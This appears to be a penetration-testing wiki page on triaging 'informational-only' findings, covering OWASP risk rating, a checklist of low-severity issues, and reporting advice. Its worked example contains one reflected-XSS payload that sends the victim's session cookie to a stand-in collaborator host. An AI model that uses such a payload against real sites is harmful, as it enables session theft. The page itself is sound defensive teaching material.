# Informational-Only Issues (Non-Reportable — Without Proof of Exploitability)

An **informational-only** finding is an observation that fails to clear the bar for a reportable vulnerability on its own — it describes a condition, not a demonstrated impact. The formal grounding for the distinction is the [OWASP Risk Rating Methodology](https://owasp.org/www-community/OWASP_Risk_Rating_Methodology): risk is a function of **Likelihood × Impact**, and the resulting severity matrix runs from **Note** (the lowest band, both factors low) up through Low, Medium, High, to Critical. An issue that scores at the "Note" band, or that has no demonstrable technical or business impact at all, is informational — it belongs in the report as context, not as a rated finding. Bug-bounty programs formalize the same idea in their triage taxonomies; [Bugcrowd's Vulnerability Rating Taxonomy](https://bugcrowd.com/vulnerability-rating-taxonomy) is the widely-referenced public example of a program codifying which classes of report are accepted as a rated vulnerability versus closed as informational/out-of-scope.

The list below is a working checklist of conditions that are **informational only unless proof of exploitability or a specific policy violation is attached** — the qualifier matters as much as the item itself; several of these (missing headers, verbose errors, self-XSS) become fully reportable the moment a tester attaches a working proof-of-concept.

---

## Application & Web Layer

- Unauthenticated Cross-Site Request Forgery (CSRF)
- Logout CSRF
- Clickjacking / UI Redressing (without proof of impact)
- Content Spoofing / Text Injection (without proof of exploitability)
- Presence of autocomplete or save-password functionality
- Missing Security "Best Practices"
- Missing or Misconfigured HTTP Security Headers (e.g., `X-Frame-Options`, `Content-Security-Policy`)
- Use of known-vulnerable or outdated libraries (without proof of exploitability)
- Reflected File Download (without exploitability)
- Intentional Open Redirects (without exploitability)
- Missing Cookie Flags (`HttpOnly`, `Secure`, `SameSite`)
- CSV Injection (without proof of exploitability)
- Self-Exploitation, including "Self-XSS"

---

## Server & Protocol-Level

- Banner Disclosure on Public/Common Services
- Software Version Disclosure
- Verbose or Descriptive Error Messages (e.g., Stack Traces, Server Errors, Path Disclosure)
- Disclosure of known public files or directories (e.g., `robots.txt`, `README.txt`, `CHANGES.txt`)
- DNSSEC Configuration Suggestions
- HTTP/HTTPS/SSL/TLS Security Header Configuration Suggestions (without proof of exploitability)
- Email Configuration Suggestions (e.g., Incomplete or Missing SPF, DKIM, DMARC)
- Networking Protocol Issues
- Internal IP Address Disclosure
- Accessible Non-sensitive Files and Directories
- Attacks Requiring MITM or Physical Access

---

## Informational Findings

- Results of Automated Scanners (without manual validation or proof of impact)
- Disclosure of Sensitive Information (without exploitability)
- Email Spoofing / Descriptive Error Messages
- Authenticated Account or Email Enumeration (without full exploitability)
- Phishing or Social Engineering Techniques
- Distributed Denial of Service (DDoS) Attacks
- Lack of Antivirus Scanning for File Uploads (without exploitability)
- Unrestricted File Upload (without malware execution or proof of bypass)

---

## Authentication / Configuration Policy (Based on Program or Customer Standards)

- Weak Passwords or Absence of Multi-Factor Authentication (based on policy)
- Authentication Requirements or Configuration Gaps (as per internal standards)

---

## Worked example: the same finding, two write-ups

A missing `Content-Security-Policy` header on its own is list-item informational. The same observation, escalated with proof, is reportable. The difference is entirely in what the second write-up demonstrates:

```text
INFORMATIONAL (as submitted):
"The application does not set a Content-Security-Policy header."
-> No sink identified, no PoC. Correctly triaged as informational per the
   checklist above; recorded for the client but not scored.

REPORTABLE (escalated):
"The application does not set a Content-Security-Policy header. Combined
with the reflected-parameter sink in /search?q=, this allows execution of
attacker-controlled script with no CSP to block it:
  https://target.example/search?q=<script>document.location=
  'https://collab.example/c?'+document.cookie</script>
Confirmed callback received at collab.example with the victim's session
cookie (screenshot attached)."
-> Now a demonstrated XSS with a working PoC. Score and report as XSS,
   citing the missing CSP as a contributing/aggravating factor, not as
   the finding itself.
```

The checklist item never changes; what changes is whether the tester did the work of connecting the observation to an exploitable sink.

## Detection — is this really informational?

Before writing something off as informational, actively try to disprove it:

- **Verbose errors and version/banner disclosure**: does the disclosed version map to a known CVE with a public exploit? If so, this is no longer informational — it is the reconnaissance step for a reportable finding, and the finding is whatever that CVE grants, not the disclosure itself.
- **Missing security headers**: is there a reflected or DOM sink on the same origin that the missing header (`CSP`, `X-Frame-Options`) would otherwise have blocked? If yes, chain them (see the worked example above).
- **CSRF without authentication / logout CSRF**: does the target endpoint change state in a way that has real consequence even unauthenticated (e.g., resetting a public setting, triggering a costly operation)? Most logout/unauthenticated CSRF genuinely has no demonstrable impact, which is why it stays on the list — but check before assuming.
- **Self-XSS**: can the payload be delivered to a *different* user without their cooperation (via a stored field, a shared link, a CSRF'd form submission)? If yes, it is stored or CSRF-chained XSS, not self-XSS, and is reportable.
- **Scanner output**: has each finding been manually reproduced against the live target, or only asserted by the tool? Unvalidated scanner output stays informational by definition until a human confirms it.

## Remediation — how to report these

- Do not omit informational items from the report entirely; list them in a dedicated **Observations / Informational Findings** section so the client has the context, without them inflating the scored-vulnerability count or skewing the report's risk summary.
- Where policy explicitly requires a control (e.g., a client mandate for MFA on all internet-facing logins), report the gap against that named policy/standard rather than as a generic "weak password" finding — the OWASP methodology's business-impact factor is exactly this kind of contractual/compliance consideration.
- When an informational item is later confirmed exploitable during testing, move it out of the informational section and rate it using the same Likelihood × Impact process as any other finding — don't leave it duplicated in both places.

## References

- [OWASP Risk Rating Methodology](https://owasp.org/www-community/OWASP_Risk_Rating_Methodology)
- [Bugcrowd Vulnerability Rating Taxonomy (VRT)](https://bugcrowd.com/vulnerability-rating-taxonomy)
- [OWASP Web Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

## Related
- Sensitive-Data-Exposure — frequently reported as informational
- [[Misconfiguration-Vulnerabilities]] — many low-severity config findings
- [[Crypto-and-Configuration/HTTP-Security-Response-Headers/HTTP-Security-Response-Headers|HTTP Security Response Headers]] — missing headers often informational
- [[Web-Application-Penetration-Test]] — category hub
